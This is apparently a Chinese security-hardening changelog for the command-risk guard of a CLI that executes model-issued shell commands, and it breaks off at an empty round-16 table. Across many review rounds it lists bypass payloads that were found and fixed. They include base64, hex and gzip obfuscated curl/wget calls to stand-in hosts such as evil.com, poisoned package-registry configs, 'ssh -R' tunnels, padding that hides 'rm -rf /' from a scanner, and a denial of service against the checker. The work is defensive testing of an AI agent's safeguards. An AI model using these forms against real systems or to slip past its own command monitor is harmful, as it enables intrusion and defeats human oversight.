# 安全审计修复（security/audit-hardening 分支）

本分支把七轮独立红队验收发现的缺口落到真实代码，覆盖 P0-1 ~ P0-12。

## 改动

- 新增 `tuan_cli/core/command_risk.py`：quote-aware 按段判定、写法归一化、
  读包管理器配置与 Makefile `include`、解析式状态写保护、出网真源统一；
  接线到 `tools/shell.py` 阶段 0.05 与 `core/command_guard.py`。
- `tools/shell.py`：白名单命中不再 `_ALLOW` 短路；`safety_check` 服务缺失不再
  短路；TOCTOU 脚本检查改分块（解除 >2048 字节良性脚本误杀）；降级裸 Popen
  补 `sanitize_env()`；解除良性 env 前缀硬误杀。
- `net_gate.py`：链路本地/未指定地址不再当回环；用户配置 `base_url` 只在
  同时属于 preset 清单时才进 provider 白名单；`_RESOLVED_IPS` 记
  `(过期时间, 端口, 来源域名)`，端口未知时只允许 80/443/8443 且来源域名仍被允许。
- `core/regret.py`：undo 前校验 blob 路径与 digest 自洽，`ok`/`note` 如实反映跳过。
- `core/whitelist.py`：`add()` 增补评分、效应层、统一风险评估的准入判定。

## 二次完善（对抗性复核后）

- 修复补丁自身引入的**功能回归**：`getaddrinfo` 返回的 sockaddr port 常为 0，
  单纯「严格匹配端口」会误伤正常的 `connect(IP, 443)` 供应商调用。改为三元组
  `(exp, port, hostname)`：端口已知严格匹配；端口未知时限定供应商常规端口并复核
  来源域名，`P1` 的 :22 / :6379 端口复用仍被拒。
- 补齐 **home 侧包管理器配置**：`config_registry_risk` 同时扫工作区与
  `~/.npmrc` / `~/.pip/pip.conf` / `~/.cargo/config.toml` 等；`state_write_risk`
  阻止模型输出一行重定向改写这些安全配置。
- `makefile_recipes` 的 `include` 递归深度 3 → 8 并加 visited 去重；
  `WRITE_API_RE` 补 `copy`/`copytree`/`rmtree`/`sed -i` 等形态。
- 类型注解 `dict[str, tuple[float, int, str]]` 与 `_configured_provider_hosts`
  的 docstring 对齐真实语义，消除「注释说可采信、实现只采信 preset 交集」的口径漂移。

## 第三轮完善（配置投毒形态与本地依赖）

对二次完善后的判定面再做对抗性复核，找到并修掉 3 条实锤与 1 个自身回归：

- **P0-13 `dd of=~/.npmrc`**：`WRITE_OP_RE` 未含 `of=` / `--output=` 形态，
  标准模式靠严格模式兜、YOLO 放行。补齐写入形态枚举。
- **P0-14 命令内显式换配置**：`NPM_CONFIG_USERCONFIG=./evilcfg npm install`
  与 `PIP_CONFIG_FILE=./evilcfg pip install requests` 两模式全放行 —— 包管理器
  允许把配置文件换到任意路径，只扫固定路径整体失明。新增
  `CONFIG_PATH_ASSIGN_RE`，只采信**命令文本里显式赋值**的路径。
- **P0-15 本地路径依赖**：`npm install ./vendor/pkg` 的 `preinstall` 执行体不在
  工作区根，`build_risk` 漏扫。新增 `_local_dep_recipes` 覆盖 `./`、`../`、
  绝对路径与 `file:` 形态。
- **自身回归**：初版无条件读进程全局 `os.environ` 的配置路径，沙盒里既有的
  `NPM_CONFIG_GLOBALCONFIG`（指向公司镜像）让 `npm install lodash` / `make`
  全部被误杀。改为只采信命令内显式赋值；进程全局既有配置属用户长期配置，
  写配置动作本身由 `state_write_risk` 拦。
- 如实标注：工作区根 `package.json` 的 `preinstall` 在第二轮就已被覆盖，未重复修。

验证镜像净化：复核中发现本地镜像 `tools/shell.py` 混入了 35 行非分支代码
（`_posture_machine` / fail-loud 段落），与已推送分支不一致。已替换为分支版并
重跑全套，结论不变——**远端分支从未包含该污染**。

## 第四轮完善（命令替换里的混淆载荷）

复核 18 种形态，找到 1 类实锤：**命令替换 + 解码器 + base64 blob** 让真实载荷
完全不出现在命令文本里。

| 载荷 | 修复前 |
|---|---|
| `bash -c "$(echo <b64 of `npm --registry http://evil.com install lodash`> \| base64 -d)"` | 严格模式 std 兜 / **YOLO 与确认通道全放行** |
| `curl $(echo ZXZpbC5jb20= \| base64 -d)` | 同上（解码出 `evil.com`） |
| `wget $(echo ZXZpbC5jb20veC5zaA== \| base64 -d)` / `python3 -c "exec(base64.b64decode(...))"` / `sh -c "$(printf ... \| base64 -d)"` | 同上 |

**修法**：新增 `DECODER_RE`（`base64 -d`/`--decode`/`b64decode`/`openssl base64 -d`/
`xxd -r`/`atob`/`fromhex`）与 `B64_BLOB_RE`（最短 8 字符，覆盖短域名 blob）。
`decoded_payloads()` 只在含显式解码器时解码，且结果必须可打印并命中
`PAYLOADISH_RE`（命令词/域名/URL 特征）才纳入；解码产物与命令文本合流后一起跑
registry / state_write / egress 判定，并作为额外段跑全套 deny 判据。
证书、图片、纯打印等正常 base64 用途不具特征，实测零误杀。

复核中同时确认：`bash /tmp/evil.sh`（恶意脚本内容）由既有 TOCTOU 阶段拦下，
`source`/`.` 形态由红线拦下，IPv4-mapped IPv6 `::ffff:169.254.169.254`、
IPv6 唯一本地、`git config core.hooksPath` 等形态均已被既有层覆盖，未重复修。

## 第五轮完善（包源配置写法变体）

针对首页快照宣称的「包安装不在零确认良性桶、效果层 gate」做复核，找到 3 条
配置写法实锤（修复前 std / YOLO 均 ALLOW）：

| 形态 | 文件 |
|---|---|
| `@myscope:registry=http://evil.attacker.example` | `.npmrc`（npm scoped registry） |
| `npmRegistryServer: "http://..."` | `.yarnrc.yml`（Yarn Berry） |
| `[[index]] url = "http://..."` / `[[tool.uv.index]] url = ...` | `uv.toml` / `pyproject.toml` |

旧 `REGISTRY_LINE_RE` 只认 `registry=` / `index-url=` / `extra-index-url=`，
且配置文件清单只有 5 个固定名。修法：清单补 `.yarnrc` / `.yarnrc.yml` /
`pyproject.toml`（home 侧同步）；正则扩到 scope 前缀、YAML 冒号键、
`default-index` / `publish-url`；uv 文件加 `[[index]]` / `[[tool.uv.index]]`
段感知，只在段内采信 `url =`，避免 `[project.urls]` 等正常 TOML 字段误杀。
官方源由 `OFFICIAL_REGISTRY_HOSTS` 豁免。

**复核确认首页宣称成立**：`npm install lodash` / `pip install requests` /
`cargo install ripgrep` 的效应层裁决是 `ask + containment_required=True`
（`E-EGRESS` / `E-SUPPLY`）；本机探测到 `bwrap-hardened` 后端，改走隔离执行
而非裸跑；无强后端且无确认通道时效应层明确 fail-closed 拒绝。即
「a human confirms once, or a real isolation backend contains it」与实现一致。

**如实标注的口径漂移（未改代码）**：`is_benign_dev_command("npm install lodash")`
返回 `True`，与首页「Package installs are deliberately not in that bucket」
措辞不一致；但安装命令被效应层的后果判据 gate 住，安全结果不受影响。这属于
标签口径而非安全缺口，改动会牵动严格模式既有行为，故只记录不动。

另复核 6 种运行时拼接 / 解析器写法（变量拼接域名、`curl --resolve` /
`--connect-to` / `-x`、`ssh -R`、`python socket`、多层 base64）均已被前几轮
的出网真源与混淆展开层覆盖，未重复修。

## 第六轮完善（分块边界 / 账本删除面 / TUAN_HOME 前缀）

回头复核最初几轮发现但没完全收口的两个面，找到 3 条实锤：

| 编号 | 载荷 | 修复前 |
|---|---|---|
| P0-18 | 脚本里用注释填充把 `rm -rf /` 顶到 1200 字节分块边界（pad 1193–1197） | TOCTOU 阶段漏检，**YOLO 整体放行** |
| P0-10b | journal 投毒 `pre: {"src/keep.txt": ""}` | undo 把本就存在的工作区文件当「命令新增」删掉，回报 `ok:true`「已还原」 |
| P0-19 | `TUAN_HOME=/tmp/evilhome python3 -c "open('/tmp/evilhome/config.yaml','w')..."` | 统一风险评估不覆盖命令内显式改的状态目录（靠既有层兜住） |

**修法**：
- `_check_script_content` 改**重叠窗口**：读全文上限 8192，按 `WINDOW=1200 / STEP=900` 切片，相邻片重叠 300 字符，任何短于 300 字符的危险模式必完整落在某片内；单片仍 <2048 超长哨兵，良性长脚本零误杀。
- `core/regret.py` 新增 `_valid_record` / `_assert_records_intact`：正常 `commit` 一定同时落 `checkpoints/<id>` 元数据并接线性链，因此要求 checkpoint id 合法、元数据文件存在且 `id`/`files`/`command` 与记录一致、`parent` 等于 journal 中紧邻前一条记录的 id。篡改单条 journal 不再足以驱动删除或还原；undo 前逐条校验，任一不自洽即整次 fail-closed（不做任何变更）。
- `state_write_risk` 解析命令内 `TUAN_HOME=<path>` 前缀，把该路径并入受保护目录。

**测试口径更新**：第三/四轮里两个用 `_append` 手工投毒的旧测试原本断言 `undo` 返回 `skipped`，现改为断言 `RegretError: 自洽校验失败`（更强的 fail-closed 语义）；`verify_fixes.py` 端到端 C 段同步。既有 `test_regret_pill.py` 15 条全部走 `capture/commit`，不受影响。

**复核确认无需改的**：后台 `!` 路径确实调用 `_pre_exec_guard`（新层已覆盖）；`command_guard` 非 run_shell 路径对新形态全部 BLOCK；`~/.tuan/` 绝对路径、`.bak`、`cp` 覆盖等写保护变体均已被既有层拦下。

## 第七轮完善（hex 解码形态与解析 IP 类别）

| 编号 | 载荷 | 修复前 |
|---|---|---|
| P0-20 | `bash -c "$(echo <hex of curl ... \| sh> \| xxd -r -p)"`、`python3 -c "exec(bytes.fromhex(<hex>).decode())"` | std / YOLO / 确认通道全放行 |
| P0-21 | `_remember_resolved("localhost", ...)` 记入任意外部 IP | Internet OFF 下 `connect(IP, 443)` 以「已批准域名的近期解析结果」放行 |

**P0-20 是补丁自身的声明-实现漂移**：第四轮 `DECODER_RE` 声明了 `xxd -r` /
`fromhex` / `unhex` 等 hex 解码器，但 `decoded_payloads()` 只做 `base64.b64decode`
——hex blob 解出来是乱码，过不了 `PAYLOADISH_RE`，等于给 hex 载荷留了明路。修法：
`HEX_BLOB_RE`（偶长、至少 16 个十六进制字符）+ `HEX_DECODER_RE`，只在 hex 解码器
出现时用 `bytes.fromhex` 解出文本，与 base64 产物合流走同一套可打印/特征校验与
全套 deny 判据。哈希值等正常 hex blob 解码后不可打印或不具特征，零误杀。

**P0-21**：`_remember_resolved` 原本对 `kind == "local"` 也记解析结果，而
`check_connect` 端口未知分支只复核 `classify_host(hostname)` 的 `allowed`——
`localhost` 被允许只是因为回环豁免，不是批准过的出网目的地，其解析 IP 却能让
任意外部 `:443` 搭便车。修法：只记 `kind == "provider"` 的解析结果；`check_connect`
二次判定同时要求 `kind == "provider"`。真供应商域名解析 → `connect(IP, 443)` 正常
放行、`:22` 仍拒绝；`localhost` 不再记入。

**如实标注的设计取舍（未改代码）**：`_guard_ast_scan` / `_guard_redline` /
`_guard_safety_check` 在用户人工确认放行致命操作时仍 `return _ALLOW` 短路剩余
deny 型阶段（分类器、污点追踪）。这是「人在回路明确签字」与纵深防御之间的取舍，
且阶段 0.05 统一风险评估在所有短路点之前已跑完。改动会牵动人工放行语义与既有
确认流程，涉及面大、收益边界模糊，故只记录不强改。

## 第八轮完善（EXTERNALLY_IRREVERSIBLE 标注写法变体）

顺着首页快照宣称「git push / curl / cloud CLIs are tagged
EXTERNALLY_IRREVERSIBLE (compensation advice only)」逐条核，找到 **13 条漏标**：

| 形态 | 旧正则为何漏 |
|---|---|
| `git -c user.name=x push`、`git -C /repo push`、`git lfs push` | 旧规则只认 `\bgit\s+push\b`，全局选项 / 换目录 / lfs 子命令形态全部漏 |
| `gsutil rm/cp`、`docker/podman push`、`helm upgrade`、`firebase/netlify deploy`、`poetry/cargo publish`、`vercel --prod` | 云 CLI 表只列 `aws\|gcloud\|az\|gh\|kubectl\|terraform\|ansible`，发布表只列 `npm\|pypi\|twine\|pip` |

**修法**：`git push` 规则扩成允许前置 `-c/-C/--*` 全局选项与 `lfs` 子命令（**替换**原规则而非新增，保持既有 `git push ... && curl ...` 命中数 2 不变）；新增一组云/发布 CLI 的外部副作用动词规则（`push|publish|deploy|upgrade|upload|rm|cp`），并单独处理 `vercel --prod/--yes` 的隐式部署写法。只匹配外部副作用动词，`cargo build` / `docker run` / `npm install` 等本地形态不误标。

**复核确认首页其它宣称成立**：`tuan rewind --pill-undo N` 在 `build_parser()` 里确实注册且 `cli/cmd_rewind.py` 有处理分支；`core/command_risk.py` 顶层常量与函数全部有引用，无第四轮那种「声明解码器却不解」的残留；`child_guard` 的 `ENV_REGRET_DISABLE` / `TUAN_REGRET_SCOPE=off` 读的是**父进程** `os.environ`，命令内 `TUAN_REGRET_DISABLE=1 bash ...` 前缀不影响前像钩子——不是缺口，如实标注。

## 第九轮完善（解码特征的 TLD / IP 盲区）

回头复核第四轮引入的混淆展开，发现 `PAYLOADISH_RE` 本身成了新的判定面漏洞：

| 载荷 | 修复前 |
|---|---|
| `curl $(echo <b64 of evil.attacker.example> \| base64 -d)/x` | `assess=PASS`，**YOLO 与确认通道全放行**（std 靠严格模式兜住） |
| 同形态换成 `evil.dev` / `evil.info` / `metadata.google.internal` / `169.254.169.254` / `1.2.3.4` | 同上，共 6 个 b64 变体 |
| 对应 `xxd -r -p` hex 形态 2 条 | 同上 |

**根因**：`PAYLOADISH_RE` 只列了固定 TLD 白名单（`com|net|org|io|cn|ru|xyz|top`）
与命令词/`https?://`；解码产物若为纯 IP 或非常见 TLD 域名，就判「不像载荷」不进入
`decoded`，`effective` 与按段判定都看不到真实目的地。这是典型的「为控误杀加的门槛
反而变成绕过」——与第八轮的标注漏写法同源。

**修法**：改用与 `egress_risk` 同口径的通用特征——任意点分域名
`(?:[A-Za-z0-9-]+\.)+[A-Za-z]{2,}`、任意 IPv4、`https?://`、命令词、`--` 选项，
不再依赖 TLD 枚举。正常证书/图片 blob（解码不可打印）与纯打印文本不含这些特征，
实测 9 条良性基线零误杀；`printf ZXZpbC5jb20= | base64 -d` 虽解出 `evil.com`，
但 `egress_risk` 要求 URL/IP/网络动词语境，纯打印仍正常放行。

**复核确认无需改的**：单 `&` 分段、`<(...)` 进程替换、`sudo`/`env`/`timeout`/`xargs`
前缀、`curl --resolve` 均已被分段器与统一风险评估覆盖；`WhitelistManager.add` 复用
`assess`，新混淆形态同样拒绝入白名单。`XDG_CONFIG_HOME=...` 前缀写非 tuan 路径的
载荷 `assess` 未覆盖，但既有层在两种模式下都拦下，如实标注为边界而非缺口。

## 第十轮完善（域名扩展豁免绕过 / 命令行配置路径）

复核 `egress_risk` 与 `state_write_risk` 里两处「为控误杀加的门槛」，找到 2 组实锤：

| 编号 | 载荷 | 修复前 |
|---|---|---|
| P0-24 | `curl http://evil.sh/`、`evil.py` / `evil.js` / `evil.md` URL 形态，`ping evil.sh`、`getent hosts evil.sh`、`dig @evil.sh`、`ssh user@evil.sh`、`ssh -R 8080:evil.sh:80` | `assess=PASS`，**YOLO / 确认通道全放行**（std 靠严格模式兜） |
| P0-25 | `npm install --userconfig=<恶意 npmrc>`、`npm --userconfig=<p> install`、`--userconfig <p>`、`pip install --config <p>`、`uv sync --config-file <p>` | 两模式 + 确认通道全放行，从攻击者源装包 |

**P0-24 根因**：`FILE_EXT_RE` 让任何以 `.sh/.py/.js/.md/.json/...` 结尾的点分串一律跳过出网判定——这本是为修「notes.txt / long.sh 被当域名误拒」加的门槛，结果真域名 `evil.sh` 整体落在判定面外。与第九轮 `PAYLOADISH_RE` 枚举 TLD 是同一型。修法：URL 主机位置一律当域名；域名正则分支只对**明确处于网络目标语境**的扩展结尾 token 采信（`_looks_like_network_target` 看最近 64 字符内是否有网络动词/`@`，并排除 `>` 重定向与 `-o/--output` 下载输出），文件名/路径/输出目标仍按旧门槛豁免。

**P0-25 根因**：第五轮只修了环境变量赋值 `NPM_CONFIG_USERCONFIG=<p>`，命令行选项 `--userconfig=` / `--config` / `--config-file` 没进 `config_registry_risk` 的扫描目标。修法：新增 `CONFIG_PATH_OPTION_RE`，与 `CONFIG_PATH_ASSIGN_RE` 合并追加 targets。

**顺带修两处既有 fail-closed 误报（非安全缺口，如实标注）**：
- `git diff > patch.diff` 被「拒绝外部目标 patch.diff」误拒（`patch.diff` 不在 FILE_EXT_RE 里）：域名分支加重定向输出目标豁免；
- `npm --userconfig=/home/box/.npmrc install lodash` 被写保护误判「写入包管理器安全配置」（`install` 命中写操作 + `.npmrc` 出现在命令里）：`state_write_risk` 改 `_config_name_in_write_context`，只在配置名处于写目标语境时拦。10 条历史写配置形态（`>` / `tee` / `of=` / `cp` / `install -m` / 解释器 API / `sed -i` 等）逐条复测仍全部拦下。

**复核确认无需改 / 如实保留**：`cargo --config net.git-fetch-with-cli=true build` 仍被「拒绝外部目标 net.git」误拒（配置 key 被域名正则抓到），属既有 fail-closed 误报；为消它开口子会让 `evil.sh-x` 之类形态漏判，故不改。`echo x > ~/.yarnrc.yml` 命中 `.yarnrc` 前缀名（理由略偏、拦截正确）属小口径偏差。headless 严格模式的 4 条无害基线误杀与第九轮完全一致，非回归。

## 第十一轮完善（11 类问题批量收口）

本轮用三组批量探测（40 + 31 + 30 条载荷）系统复核分段、前缀、包源、写保护、
Makefile、编码形态、标注、误报，确认 **10 个独立问题（P0-26 ~ P0-36）**，另由回归测试抓到 1 个补丁自身引入的回归。

| 编号 | 问题 | 修法 |
|---|---|---|
| P0-26 | `touch /home/box/.tuan/config.yaml` 全模式放行 | `WRITE_OP_RE` 补 `touch` |
| P0-27 | `node -e "appendFileSync('/home/box/.tuan/config.yaml')"` 全放行 | `WRITE_API_RE` 补 appendFile/writeFile/createWriteStream |
| P0-28 | `curl http://${H}.com/x`（运行时拼接域名）YOLO/确认通道放行 | `RUNTIME_HOST_RE` + 网络语境下按「不可静态判定」拒绝 |
| P0-29 | `MAKEFLAGS=--makefile=<恶意 Makefile> make` 全放行 | `build_risk` 从 segment 提取 MAKEFLAGS/GNUMAKEFLAGS 里的 makefile 目标 |
| P0-30 | `npm install file:vendor/pkg` 不带 `./` 时子包 preinstall 逃出判定面 | 本地依赖循环补 `file:` 相对路径归一化 |
| P0-31 | `bash -c "$(echo <gzip→b64> \| base64 -d \| gunzip)"` 全放行 | `decoded_payloads` 加 gzip 解压层 |
| P0-32 | `rev` 反转编码（含反转后仍是 base64 的二层形态） | `DECODER_RE` 加 rev/tac + 反转 token 尝试 + 二次 base64 解码 |
| P0-33 | `python3 -c "exec(chr(99)+chr(117)+...)"` 确认通道放行 | `decoded_payloads` 还原 `chr(N)` 序列 |
| P0-34 | `npm dist-tag/unpublish`、`helm uninstall`、`gh release delete` 等漏标 EXTERNALLY_IRREVERSIBLE | `_IRREVERSIBLE` 补 registry 元数据 / 集群 / GitHub 远端资源动词 |
| P0-35 | `cargo --config net.git-fetch-with-cli=true build` 被误拒「外部目标 net.git」 | 域名分支排除 `--config/-c` 后的 key token（不含 `://` 才排除） |
| P0-36 | `echo x > ~/.yarnrc.yml` 理由命中短名 `.yarnrc` | 保护名按长度降序匹配 |

**补丁自身回归（由既有测试抓到）**：批量替换时 `WRITE_OP_RE` 首行丢了
`(?i)>>?|` 前缀，导致 `>` 重定向写配置形态整体失效，3 条既有测试立刻变红；
修回后 189 passed。这又是「收紧规则时误伤自身」的一例，故每轮都先跑既有回归。

**如实标注的非问题**：`curl $(echo ZXZpbC5jb20=)` 无显式解码器，运行时展开为非法主机名，
不构成可执行绕过；`tuan rewind --pill-undo 1 --force`、`aws lambda invoke` 等是 CLI
命令名/标注类载荷，`assess` 本就不该拦命令文本，其 EXTERNALLY_IRREVERSIBLE 标注已由
`classify` 覆盖。`curl -o out.json https://api.github.com/repos` 在 Internet OFF 下被拒是预期行为。

## 第十二轮完善（12 类问题批量收口）

两组批量探测（46 + 20 条载荷），确认 **12 个独立问题（P0-37 ~ P0-48）**：

| 编号 | 问题 | 修法 |
|---|---|---|
| P0-37 | 全角/兼容字符域名 `ｅｖｉｌ.com` 逃出点分域名正则 | `assess` 对判定文本做 NFKC 归一化（不改执行串） |
| P0-38 | `cmake -P <恶意脚本>` 全模式放行 | `BUILD_VERBS` 加 cmake/ninja/just；新增 `script_body_recipes` 读显式执行体文件 |
| P0-39 | `ninja -f <恶意文件>` 同上 | 同上，`-f` 解析进 explicit |
| P0-40 | `just --justfile <恶意文件>` 同上 | 同上，`--justfile`/`--justfile=` 解析 |
| P0-41 | `tox -c <恶意文件>` 同上 | 同上，`-c`/`--config-file` 解析 |
| P0-42 | `npm run --prefix <dir> evil` 不读子目录 scripts | `--prefix` 把 `<dir>/package.json` 加入执行体清单 |
| P0-43 | `perl pack('H*', <hex>) \| sh` 拼出真命令全放行 | `DECODER_RE` / `HEX_DECODER_RE` 加 `pack('H*'`，hex blob 解出文本 |
| P0-44 | `command_guard` 用 `os.getcwd()` 当 workspace，与主路径不同源 | 改取 `storage_paths.workspace_dir()` |
| P0-45 | `git config -f x.yaml` 被「外部目标 x.yaml」误拒 | `_NET_TARGET_CTX_RE` 里 git 需带 clone/fetch/push 等出网子命令 |
| P0-46 | 合法 checkpoint 元数据 + 篡改 journal 的 `pre` 字段仍可删工作区文件 | checkpoint 元数据加 `pre_digest`，`_valid_record` 校验 |
| P0-47 | `git config -f /home/box/.tuan/config.yaml` 写状态目录全放行 | `WRITE_OP_RE` 加 `git config`（只有命令里出现受保护路径才实际拒绝） |
| P0-48 | `git config --get user.name` / `git config user.email` 的 key 被当域名误拒 | 域名分支只跳过紧跟 git config 的第一个点分 token，真 URL/IP 仍拦 |

**如实标注的非问题**：`dd of <path> if=...` 不是合法 dd 语法（`of=` 才有效），属无效载荷；`npm run --prefix <空目录>` / `curl $(echo ZXZpbC5jb20=)` 同理；`curl -o out.json https://api.github.com/repos` 在 Internet OFF 下被拒是预期行为。第十二轮 `classify` 的 15 条远端副作用写法变体**零漏标**（第十一轮补丁生效）。

## 第十三轮完善（13 类问题批量收口）

两组批量探测（56 + 35 条载荷），确认 **13 个独立问题（P0-49 ~ P0-61）**，其中 2 个是本轮补丁自身引入的误杀。

| 编号 | 问题 | 修法 |
|---|---|---|
| P0-49 | `base32 -d` 编码载荷全模式放行 | `B32_BLOB_RE` + `base64.b32decode`，`DECODER_RE` 加 base32 |
| P0-50 | `openssl enc -d -a` 声明未接线 | `DECODER_RE` 补齐，B64 blob 合流 |
| P0-51 | `uudecode` 声明未接线 | `DECODER_RE` 补齐（真实多行 uuencode 格式仍是边界） |
| P0-52 | `awk 'BEGIN{printf "%c%c%c%c",99,...}' \| sh` 逐字符拼命令 | `RUNTIME_CMD_ASSEMBLY_RE` + 执行 sink 判定 |
| P0-53 | `sed y/.../` 字符替换编码送入解释器 | 同上 |
| P0-54 | `openssl s_client -connect evil.example:443` 整条跳进出网判定面 | `NET_VERB_RE` 补 openssl/s_client/aria2c 等 |
| P0-55 | `os.makedirs('/home/box/.tuan/evil')` 写状态目录 | `WRITE_API_RE` 补 makedirs/mkdir/symlink/link |
| P0-56 | `pnpm/yarn/uv publish`、`gem push` 漏标 EXTERNALLY_IRREVERSIBLE | `_IRREVERSIBLE` 补其它发布器 |
| P0-57 | `requirements.txt` 的 `--index-url` 不扫，`pip install -r` 读攻击者源 | `CONFIG_FILES` 补 8 类文件、`BUILD_VERBS` 补 bundle/conda/twine/gem |
| P0-58 | `setup.cfg`/`.condarc`/`Gemfile`/`settings.xml`/`.pypirc` 自定义源不扫 | `CONFIG_URL_RE` + `_is_source_line` 源声明语境提取；官方源补 6 个 |
| P0-59 | home 侧 `~/.cargo/config`、`~/.condarc`、`~/.gemrc` 不扫 | `HOME_CONFIG_FILES` 补齐 |
| P0-60 | **补丁自身误杀**：`setup.cfg` 项目主页 `url = https://github.com/...` 被当自定义源，`pip install .` 全误杀 | URL 提取限定为源声明行（键名 / YAML 列表 / `<url>` / `sources:`） |
| P0-61 | **补丁自身误杀**：`bash -c "$(echo hello \| tr a-z A-Z)"` 被算成拼接执行体 | sink 去掉 `$(`/反引号，只保留 `\| sh`/`eval`/`exec(`/`system(`/`popen(` |

**P0-60 / P0-61 是这轮最该记的部分**：为覆盖新形态而扩大的判定面，立刻反噬到正常用法，靠良性基线回归在推送前抓到。这与第十一轮 `WRITE_OP_RE` 前缀丢失是同一类纪律问题——每轮必须「先跑既有回归，再收紧」。

**如实标注的非问题**：`bash -c "$(echo pbyq | sed y/...)"`（输出 `curl` 无参数，无 sink，不可执行）；`npm pack` / `docker tag` / `git tag -d` / `helm repo add` 是本地操作，不该标 EXTERNALLY_IRREVERSIBLE；`gradle.properties` 的 proxyHost 形态不是包源 URL，仍属边界；`curl -o out.json https://api.github.com/repos` 在 Internet OFF 下被拒是预期行为。白名单准入复用 `assess`，本轮 4 个新形态自动拒绝（验证项，非独立问题）。

## 第十四轮完善（12 类问题批量收口）

四组探测（分段/前缀 12 + 配置路径 8 + 编码 8 + net_gate/effects 16，另有 48 条变异引擎与 24 条配置声明变体），确认 **12 个独立问题（P0-62 ~ P0-73）**。

| 编号 | 问题 | 修法 |
|---|---|---|
| P0-62 | `pip install -c <恶意 cfg>` 全模式放行 | `CONFIG_PATH_OPTION_RE` 补 `-c` |
| P0-63 | `binascii.unhexlify(<hex>)` 还原命令，确认通道放行 | `DECODER_RE` / `HEX_DECODER_RE` 补 `unhexlify(` |
| P0-64 | `zlib.decompress(base64.b64decode(...))` 还原命令 | `DECODER_RE` 补 `zlib.decompress` + bytes 解压层 |
| P0-65 | `.npmrc` 的 `proxy=` / `https-proxy=` 不扫 | `REGISTRY_LINE_RE` 补代理键名 |
| P0-66 | `requirements.txt` 的 `-i` 短选项不扫 | `CONFIG_SOURCE_LINE_RE` 短选项/`-e`/VCS 行 + `_is_source_line` |
| P0-67 | `setup.cfg` 的 `find_links =` 不扫 | 键名补 `find[-_]links` |
| P0-68 | `gradle.properties` 的 `systemProp.http.proxyHost=<host>` 不扫 | `CONFIG_PROXY_HOST_RE` 提取非 URL 主机 |
| P0-69 | `requirements.txt` 的 `git+https://<host>/r.git` VCS 依赖不扫 | 源行识别 + URL 提取 |
| P0-70 | `pyproject.toml` 的 `[tool.poetry.source] url =` 不扫 | `CONFIG_POETRY_URL_RE` |
| P0-71 | `setup.cfg` 的 `dependency_links =` 不扫 | 键名补 `dependency[-_]links` |
| P0-72 | `.npmrc` 的 `//<host>/:_authToken=` 会把凭据发给该 host | `CONFIG_AUTH_HOST_RE` 提取主机 |
| P0-73 | **补丁自身误杀**：`state_write_risk` 用子串匹配，`/home/box/.tuan2/config.yaml` 因含 `.tuan` 前缀被拒；`cat <受保护文件> \| tee /tmp/other` 也误杀 | 改「只检查写目标」：解析 `>`/`tee`/`of=`/`-o`/`-f`/引号路径字面量再比对；7 条历史写形态逐条复测仍全拦 |

**如实标注的非问题**：`ECHO X > ~/.TUAN/CONFIG.YAML`（大写 `ECHO` 非内建、`~/.TUAN` 目录不存在，重定向即失败，Linux 大小写敏感）属无效载荷；`is_benign_env_prefix` 的 6 种前缀滥用全被出网判定拦下；`TUAN_INTERNET_ALLOW` 环境变量不直接改 `classify_host`（非绕过）；白名单前缀命中后不再 `_ALLOW` 短路、`assess` 仍拦；`undo(0/-1/999)` 参数边界均正常报错或空操作；`_RESOLVED_IPS` 的 8443 放行属于既有端口策略（80/443/8443）设计内；`git clean -fdx /` 的 `ask` 级后果已升 deny；`curl -o out.json https://api.github.com/repos` 在 Internet OFF 下被拒是预期行为。

## 第十五轮完善（13 类问题批量收口，含判定层 DoS）

两组探测（约 60 条载荷 + 48 条变异 + 配置声明变体），确认 **13 个独立问题（P0-74 ~ P0-86）**，其中 1 个是本轮补丁自身引入的判定层挂死。

| 编号 | 问题 | 修法 |
|---|---|---|
| P0-74 | `cmake -P <650 行注释后的恶意行>` 全放行 | `script_body_recipes` 600 行上限提到 8000 行 |
| P0-75 | `ninja -f` 同形态 | 同上 |
| P0-76 | `just --justfile` 同形态 | 同上 |
| P0-77 | `tox -c` 同形态 | 同上 |
| P0-78 | 9 层 Makefile `include` 链 + `-f` 显式文件只逐行扫、不展开 include | `explicit` 文件合并 `script_body_recipes` + `makefile_recipes`；include 深度 8→16 |
| P0-79 | `sed -i 's/a/b/' <状态目录文件>` YOLO/确认通道放行 | 写目标解析补命令动词最后参数（含引号 token） |
| P0-80 | `.npmrc` 恶意 registry 在 420 行后，400 行上限放行 | 配置扫描行数 400→8000 |
| P0-81 | 520KB 单行 Makefile 超 512KB 上限整体跳过 | 大小上限 512KB→4MB；`_long_line_chunks` 重叠窗口 |
| P0-82 | `npm install ./sub` 不读子目录 `.npmrc` | `config_registry_risk` 解析命令里的目录参数作为额外扫描根 |
| P0-83 | `cd sub && npm install` / `npm ci` 同上（单段里看不到 cd） | `build_risk` 增加 `full_command`，配置扫描用完整命令解析 cd 目标 |
| P0-84 | `cargo yank` / `gem yank` / `pnpm unpublish` 漏标 EXTERNALLY_IRREVERSIBLE | `_IRREVERSIBLE` 补 yank/撤回发布 |
| P0-85 | `cp`/`mv` 把受保护文件搬到别处被写保护误杀 | 只把命令最后参数当写目标，去掉无差别子串兜底 |
| P0-86 | **补丁自身 DoS**：长行重叠窗口生成 577 段，逐段跑红线库让判定层挂死（工作区放 520KB Makefile 即可卡死任何命令） | `RECIPE_SUSPICIOUS_RE` 便宜预筛 + 超过 400 段直接 fail-closed 拒绝 |

**P0-86 是本轮最该记的一条**：把「上限」放宽后，判定成本从线性变成可控但巨大的常数；攻击者只需在工作区放一个大文件就能让安全判定本身变成拒绝服务。修复同时收紧了判定上限与失败方向（超规模 deny 而非跳过）。

**如实标注的非问题**：`make -f MEvil.mk -C <dir>` 顺序差异、6 层变量链、进程替换 / 参数展开 / `awk system()` / `os.system()` 等分段形态全部已覆盖；`ECHO X > ~/.TUAN/CONFIG.YAML` 是大小写不存在的无效载荷；`command_guard` 与主路径在临时工作区下 `cg=ALLOW / main=BLOCK` 的 2 条差异源于 `guard_command` 取真实纳管根、探测用临时目录，非绕过；`mv <受保护文件> /tmp/x` 被红线库自身拦下属既有行为；`_RESOLVED_IPS` 的 8443 放行属既有端口策略。

## 第十六轮：闭合边界，OS 系统沙箱（P0-87 ~ P0-94）

用户口径「闭合边界，os 系统沙箱」= 不再保留「无强后端机器上判定层不能替代 OS 级隔离」这条边界，而是把 OS 级边界做成默认强制且可实证。**8 个问题**已修，其中 P0-87 是宣称/实现分裂的实锤。

| 编号 | 问题 | 修法 |
|---|---|---|
